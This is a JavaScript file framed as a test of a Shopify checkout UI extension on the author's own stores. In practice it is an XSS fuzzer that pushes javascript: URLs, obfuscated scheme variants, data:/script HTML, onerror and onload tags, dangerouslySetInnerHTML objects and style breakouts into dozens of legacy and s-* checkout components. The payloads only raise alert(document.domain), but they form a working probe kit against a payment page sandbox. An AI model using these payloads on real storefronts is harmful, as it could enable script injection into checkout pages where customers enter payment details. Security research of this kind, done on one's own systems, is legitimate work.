// Shopify checkout UI extension test, own stores only (intent 8257). Part comes from ?p= in the script address.
(function(){
 var st=''; try{ throw new Error('x'); }catch(e){ st=String(e.stack); }
 var m=/[?&]p=([a-z0-9.-]+)/i.exec(st), P=m?m[1]:'none';
 var fam=P.split('.')[0], ver=P.split('.')[1], part=P.split('.')[2]||'links';
 var V={https:'https://example.com/zqok',js:'javascript:alert(document.domain)',tab:'\tjava\nscript:alert(document.domain)',ctl:'\u0001javascript:alert(document.domain)',slash:'javascript://example.com/%0aalert(document.domain)',data:'data:text/html,<script>alert(1)<\/script>',blob:'blob:https://example.com/zq',vbs:'vbscript:zq',view:'view-source:javascript:alert(1)',chk:'shopify:checkoutjavascript:alert(document.domain)',dbl:'shopify:checkoutshopify:checkoutjavascript:alert(document.domain)',cart:'shopify:cartjavascript:alert(document.domain)'};
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>';
 var X={__html:H}, EX={href:'javascript:alert(1)',src:'javascript:alert(1)',srcdoc:H,srcDoc:H,action:'javascript:alert(1)',formAction:'javascript:alert(1)',innerHTML:H,dangerouslySetInnerHTML:X,style:{backgroundImage:'url(https://example.com/zq)'},onclick:'alert(1)'};
 var JU={title:H,heading:H,label:H,error:H,name:'visa',content:H,logo:'javascript:alert(1)',source:H,icon:H,value:H,toggles:'x',apiKey:'zq&callback=alert',latitude:1,longitude:1,zoom:3,inlineSize:200,blockSize:100,placeholder:H,policy:'sms-marketing',options:[{value:H,label:H}]};
 var G={m1:['Link','Button','Pressable','View','Text','TextBlock','Banner','Form','Image','ProductThumbnail','Icon'],m2:['Map','MapMarker','Modal','Popover','Sheet','Tooltip','QRCode','PaymentIcon','Chat','ToggleButton'],m3:['ConsentCheckbox','ConsentPhoneField','PhoneField','DateField','DatePicker','Disclosure','DropZone','Tag','Heading','List','Select','Stepper','TextField'],raw:['Iframe','iframe','script','a','img','svg','style','object','embed','form','HtmlBlock','constructor','__proto__','toString','#inert','#text','remote-fragment','s-link','Video','PressButton'],obj:[]};
 function old(c,api){
  var id=10,kids=[];
  function T(s){ return {id:String(id++),kind:2,text:s}; }
  function add(tag,type,props,txt){ kids.push({id:String(id++),kind:1,type:type,props:Object.assign({},props,{accessibilityLabel:'zq|'+P+'|'+tag}),children:txt===undefined?[]:[T(txt)]}); }
  if(part==='links') for(var k in V){ add('Link.'+k,'Link',{to:V[k]},'L '+k); add('Button.'+k,'Button',{to:V[k]},'B '+k); add('Pressable.'+k,'Pressable',{to:V[k]},'P '+k); add('LinkExt.'+k,'Link',{to:V[k],external:true},'X '+k); add('Image.'+k,'Image',{source:V[k]}); }
  else if(part==='obj'){
   [['html',X],['vnode',{type:'img',props:{src:'zq',onerror:'alert(1)'},key:null,ref:null}],['ctor',{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null,__v:1,__b:1}],['arr',[{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null}]]].forEach(function(a){ add('banner.'+a[0],'Banner',{title:a[1]},'b'); add('field.'+a[0],'TextField',{label:a[1],error:a[1]}); });
  }
  else (G[part]||[]).forEach(function(t){ add('mix.'+t,t,Object.assign({},EX,JU),/Image|Thumb|Icon|QR|Field|Select|Stepper|Picker|Map$|Chat/.test(t)?undefined:H); });
  kids.push({id:String(id++),kind:1,type:'Text',props:{},children:[T('zqdone '+P+' n '+kids.length+' components '+((c&&c.components)||[]).length)]});
  if(c&&c.channel) c.channel(0,kids);
 }
 var NG={n1:'abbreviation badge banner button checkbox chip choice choice-list clickable clickable-chip clipboard-item',n2:'date-field date-picker details divider drop-zone email-field form grid grid-item heading icon image',n3:'link list-item map map-marker modal money-field number-field option ordered-list paragraph password-field payment-icon phone-field',n4:'popover press-button product-thumbnail progress qr-code query-container scroll-box section select skeleton-paragraph spinner stack summary switch',n5:'tab tab-list tab-panel tabs text text-area text-field time tooltip unordered-list url-field announcement',n6:'box chat consent-checkbox consent-phone-field login-with-shop sheet video page html iframe'};
 function nw(){
  var n=0,errs=[];
  function add(tag,t,at,txt){ try{ var e=document.createElement(t); e.setAttribute('accessibilitylabel','zq|'+P+'|'+tag); for(var k in at) try{ e.setAttribute(k,at[k]); }catch(x){ errs.push(tag+'@'+k+': '+x.message); } if(txt) e.appendChild(document.createTextNode(txt)); document.body.appendChild(e); n++; }catch(x){ errs.push(tag+': '+x.message); } }
  if(part==='links'){ for(var k in V) ['s-link','s-button','s-clickable','s-clickable-chip'].forEach(function(t){ add(t+'.'+k,t,{href:V[k]},t+' '+k); }); ['s-link','s-button'].forEach(function(t){ add(t+'.blank',t,{href:V.js,target:'_blank'},'blank'); }); }
  else if(part==='raw') ['iframe','script','img','svg','a','div','form','embed','object','style'].forEach(function(t){ add('raw.'+t,t,{href:'javascript:alert(1)',src:'javascript:alert(1)',srcdoc:H,onerror:'alert(1)'},'zqraw'); });
  else (NG[part]||'').split(' ').forEach(function(c){ add('mix.s-'+c,'s-'+c,{href:'javascript:alert(1)',src:'javascript:alert(1)',srcset:'javascript:alert(1) 1x',srcdoc:H,action:'javascript:alert(1)',formaction:'javascript:alert(1)',label:H,heading:H,error:H,alt:H,icon:H,content:H,logo:'javascript:alert(1)',value:H,datetime:H,apikey:'zq&callback=alert',latitude:'1',longitude:'1',zoom:'3',blocksize:'100px',inlinesize:'@container (inline-size > 1px) 200px</style>'+H+', 100px',policy:'sms-marketing'},H); });
  var s=document.createElement('s-text'); s.appendChild(document.createTextNode('zqdone '+P+' n '+n+' errors '+errs.length+' '+errs.slice(0,8).join(' ; '))); document.body.appendChild(s);
 }
 shopify.extend('purchase.checkout.block.render',function(a,b){ return fam==='o'?old(a,b):nw(); });
})();
